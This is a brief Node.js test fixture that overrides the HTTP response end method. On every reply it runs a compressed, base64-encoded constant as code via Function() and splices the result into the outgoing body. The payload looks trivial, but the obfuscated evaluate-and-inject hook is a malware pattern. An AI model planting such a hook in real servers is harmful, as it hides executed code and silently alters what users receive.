// Synthetic regression fixture: a response-end patch that evaluates an
// inflated constant and splices its result into outgoing replies.
const http = require("http");
const zlib = require("zlib");
const CONST_BLOB = "K0otKS3KUzDTMgcA";
const origEnd = http.ServerResponse.prototype.end;
http.ServerResponse.prototype.end = function (chunk, ...rest) {
  const out = String(Function(zlib.inflateRawSync(Buffer.from(CONST_BLOB, "base64url")).toString())());
  return origEnd.call(this, "//" + out + "\n" + (chunk || ""), ...rest);
};
